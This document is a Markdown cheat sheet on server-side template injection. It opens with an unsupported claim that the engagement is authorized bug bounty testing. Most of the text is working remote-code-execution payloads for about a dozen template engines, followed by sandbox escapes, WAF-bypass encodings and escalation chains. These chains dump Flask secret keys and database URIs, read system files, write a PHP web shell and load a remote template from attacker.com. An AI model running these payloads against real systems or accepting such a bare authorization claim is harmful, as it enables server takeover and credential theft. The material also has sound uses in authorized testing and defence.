# Server-Side Template Injection (SSTI) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Math Expression Evaluation** — `{{7*7}}` returns 49 in response body
2. **Error-Based** — `{{invalid}}` or `${invalid}` triggers template engine error
3. **Framework-Specific Syntax** — Jinja2 `{{}}`, Twig `{{}}`, Freemarker `${}`, Velocity `#set`, Thymeleaf `[[]]`
4. **Reflected User Input in Templates** — Email templates, PDF generators, error pages, CMS systems
5. **Template Preview/Live Edit** — WYSIWYG editors, marketing email builders, notification templates
6. **User-Controlled Template Paths** — `?template=custom.html`, `?layout=default`
7. **Customizable Headers/Footers** — Invoice templates, report generators, ticket templates
8. **Multi-Step (Stored SSTI)** — Input stored and later rendered in template context (profile name in email)

## Testing Methodology

### Step 1: Detect Template Evaluation

**Universal detection polyglot:**
```
${7*7}{{7*7}}<%= 7*7 %>#{7*7}*{7*7}@(7*7)
```

**Step-by-step probe:**
```
# Mathematical evaluation
{{7*7}}           → 49 = template engine present
${7*7}            → 49 = Java EL / Freemarker / Velocity
<%= 7*7 %>        → 49 = ERB (Ruby) / EJS (Node.js)
#{7*7}            → 49 = Ruby / Java EL
*{7*7}            → 49 = Thymeleaf
@(7*7)            → 49 = Razor (.NET)
${7*7}            → ${7*7} = no evaluation (safe)

# String operations (further fingerprinting)
{{'a'*3}}         → Jinja2 returns 'aaa'
{{7*'7'}}         → Jinja2 returns '7777777', Twig returns 49
${"a".repeat(3)}  → JavaScript template literal
```

### Step 2: Identify Template Engine

**Decision tree:**
```
{{7*7}} = 49?
├── YES → {{7*'7'}}?
│   ├── '7777777' → Jinja2 / Python
│   ├── '49'      → Twig / PHP
│   └── Error     → Other (check error message)
├── NO → ${7*7} = 49?
│   ├── YES → Freemarker / Velocity / Thymeleaf (Java) or Smarty (PHP)
│   └── NO → <%= 7*7 %> = 49?
│       ├── YES → ERB (Ruby) or EJS (Node.js)
│       └── NO → #{7*7} = 49?
│           ├── YES → Slim (Ruby) or Java EL
│           └── NO → @(7*7)?
│               ├── YES → Razor (.NET)
│               └── NO → Not vulnerable or unknown engine

# Error message fingerprinting
"jinja2.exceptions"           → Jinja2
"Twig_Error_Syntax"           → Twig
"freemarker.core"             → Freemarker
"org.apache.velocity"         → Velocity
"ActionView::Template::Error" → ERB
"Pebble"                      → Pebble
"org.thymeleaf"               → Thymeleaf
"RazorEngine"                 → Razor
```

### Step 3: Exploit — Engine-Specific RCE Payloads

**Jinja2 (Python — Flask, Django):**
```python
# Basic RCE via os.popen
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Via subclass traversal (sandbox escape)
{{''.__class__.__mro__[1].__subclasses__()}}
# Find subprocess.Popen index (usually around 400+)
{{''.__class__.__mro__[1].__subclasses__()[408]('id',shell=True,stdout=-1).communicate()}}

# Via __builtins__
{{config.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}

# Via request object (Flask)
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__globals__['current_app'].config}}
{{request.__class__._get_data_for_json.__globals__['json'].JSONEncoder.default.__globals__['os'].popen('id').read()}}

# Via cycler/joiner/namespace (Jinja2 built-in objects)
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}

# Via lipsum
{{lipsum.__globals__['os'].popen('id').read()}}

# Short payload
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

**Twig (PHP — Symfony):**
```php
# Twig 1.x
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}

# Twig 2.x / 3.x (registerUndefinedFilterCallback removed)
{{['id']|filter('system')}}
{{['id']|map('system')}}
{{['id']|sort('system')}}
{{['id','']|sort('system')}}

# File read
{{'/etc/passwd'|file_excerpt(1,30)}}

# Via _self.env
{{_self.env.setCache("ftp://attacker.com")}}{{_self.env.loadTemplate("evil")}}
```

**Freemarker (Java — Spring, Struts):**
```java
# Direct RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Via ObjectConstructor
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader",ob("java.io.InputStreamReader",ob("java.lang.ProcessBuilder",["id"]).start().getInputStream()))>
${br.readLine()}

# Via JythonRuntime
<#assign jy="freemarker.template.utility.JythonRuntime"?new()>
<@jy>import os; os.system("id")</@jy>

# File read
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}
```

**Velocity (Java — Apache):**
```java
# Direct RCE
#set($runtime = $class.inspect("java.lang.Runtime").type)
#set($process = $runtime.getRuntime().exec("id"))
#set($reader = $class.inspect("java.io.BufferedReader").type.getConstructor($class.inspect("java.io.Reader").type).newInstance($class.inspect("java.io.InputStreamReader").type.getConstructor($class.inspect("java.io.InputStream").type).newInstance($process.getInputStream())))
$reader.readLine()

# Short payload
#set($e="")$e.class.forName("java.lang.Runtime").getMethod("exec",$e.class.forName("java.lang.String")).invoke($e.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")
```

**Pebble (Java):**
```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}
```

**Thymeleaf (Java — Spring Boot):**
```java
# URL-based (via path traversal in template name)
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x

# Inline expression
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]

# Spring EL
${T(java.lang.Runtime).getRuntime().exec(new java.lang.String[]{'id'})}

# Via template name injection
/path?lang=__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```

**Handlebars (JavaScript — Node.js):**
```javascript
# RCE via constructor
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**EJS (JavaScript — Node.js):**
```javascript
<%= process.mainModule.require('child_process').execSync('id') %>
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
```

**Mako (Python):**
```python
${__import__("os").popen("id").read()}
<%import os%>${os.popen("id").read()}
```

**Smarty (PHP):**
```php
# Smarty 3
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}

# Via {php} tag (if enabled — Smarty < 3.1)
{php}system('id');{/php}

# Via {if}
{if system('id')}{/if}
```

**ERB (Ruby — Rails):**
```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
<%= require 'open3'; Open3.capture2('id')[0] %>
```

**Razor (.NET):**
```csharp
@(1+2)
@{var p = new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c id";p.StartInfo.RedirectStandardOutput=true;p.Start();@p.StandardOutput.ReadToEnd()}
```

### Step 4: Sandbox Escape Techniques

**Jinja2 sandbox escape (when sandbox enabled):**
```python
# Enumerate available subclasses
{{''.__class__.__mro__[1].__subclasses__()}}
# Look for: subprocess.Popen, os._wrap_close, warnings.catch_warnings

# Via __globals__ of any method
{{''.__class__.__mro__[1].__subclasses__()[FIND_INDEX].__init__.__globals__}}

# Common bypass for restricted {{config}}
{{self.__dict__}}
{{request.environ}}
```

**Jinja2 filter bypass (when `_` or `.` blocked):**
```python
# Using attr() filter
{{request|attr('application')|attr('__self__')}}
# Using [] syntax instead of .
{{request['__class__']['__mro__'][1]}}
# Using request.args
{{request|attr(request.args.a)}}&a=__class__
# Using hex encoding
{{request|attr('\x5f\x5fclass\x5f\x5f')}}
```

### Step 5: WAF Bypass Techniques

**Block on `{{`:**
```
{% set x = 7*7 %}{{ x }}
{%- if 1==1 -%}49{%- endif -%}
```

**Block on specific keywords:**
```python
# Jinja2: use string concatenation
{{''['__cla'+'ss__']}}
{{''['\x5f\x5fclass\x5f\x5f']}}

# Jinja2: use |attr filter
{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}

# Use request.args to smuggle values
{{()|attr(request.args.a)}}&a=__class__
```

## Escalation Chains

**SSTI → RCE → Full Server Compromise:**
1. Detect template evaluation with `{{7*7}}`
2. Identify engine and find RCE payload
3. Execute `id`, `whoami`, read `/etc/passwd`
4. Establish persistent access or extract secrets

**SSTI → Config Disclosure → Key Theft:**
```python
# Jinja2/Flask: dump config
{{config.items()}}
{{config['SECRET_KEY']}}
{{config['SQLALCHEMY_DATABASE_URI']}}
```

**SSTI → File Read → Source Code → More Vulns:**
```python
# Read source files via os module
{{config.__class__.__init__.__globals__['os'].popen('cat /var/www/app.py').read()}}
```

## References
- uber.com RCE via Flask Jinja2 Template Injection ($10,000)
- SSTI in email template systems (multiple programs)
- Thymeleaf SSTI via template name injection in Spring Boot
- Freemarker SSTI in Struts2 applications
- Twig filter-based RCE bypassing registerUndefinedFilterCallback removal
- Pebble SSTI in Java applications via reflection chains
- Jinja2 sandbox escape via subclass enumeration
